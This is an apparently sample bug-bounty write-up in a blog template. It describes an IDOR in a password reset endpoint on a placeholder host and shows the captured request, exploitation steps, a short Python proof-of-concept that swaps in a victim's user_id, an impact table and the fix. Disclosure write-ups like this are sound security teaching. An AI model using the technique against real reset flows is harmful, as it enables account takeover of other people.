---
title: 'From IDOR to account takeover on a password reset flow'
description: 'A sample write-up showing every feature of the template: severity, CVE, program, code blocks, tables and callouts.'
date: 2026-10-30
tags: [idor, ato, web]
severity: critical
program: Example Corp (private)
bounty: $X,XXX
status: disclosed
draft: true
---

> **This is a sample post.** It's marked `draft: true`, so it shows up while you run `npm run dev` but is left out of production builds. Delete it or use it as a template.

## TL;DR

The password reset endpoint trusted a `user_id` sent by the client instead of the one tied to the reset token. Changing that ID let anyone set a new password for any account.

## Recon

While mapping `app.example.com` I proxied the reset flow through Burp and noticed the final step sent two identifiers:

```http
POST /api/v2/password/reset HTTP/2
Host: app.example.com
Content-Type: application/json

{"token":"8f2c…","user_id":48213,"password":"hunter2!"}
```

### Why that's suspicious

The token on its own should be enough to identify the user. A second, client-controlled ID raises the question of which one the server actually trusts.

## Exploitation

1. Request a reset for an account I own and capture the token.
2. Replay the final request with `user_id` changed to the victim's ID.
3. Log in as the victim with the new password.

```python
import requests

r = requests.post(
    "https://app.example.com/api/v2/password/reset",
    json={"token": MY_TOKEN, "user_id": VICTIM_ID, "password": "pwned!"},
)
print(r.status_code, r.json())
```

## Impact

| Factor          | Value                     |
| --------------- | ------------------------- |
| Attack vector   | Network, unauthenticated* |
| User interaction| None                      |
| Scope           | All user accounts         |

\* Needs only an attacker-owned account to mint a valid token.

## Timeline

- **2026-09-01**: Reported
- **2026-09-02**: Triaged
- **2026-09-10**: Fixed and bounty paid
- **2026-10-30**: Public disclosure approved

## Fix

The server now derives the user from the reset token and ignores any `user_id` in the body.
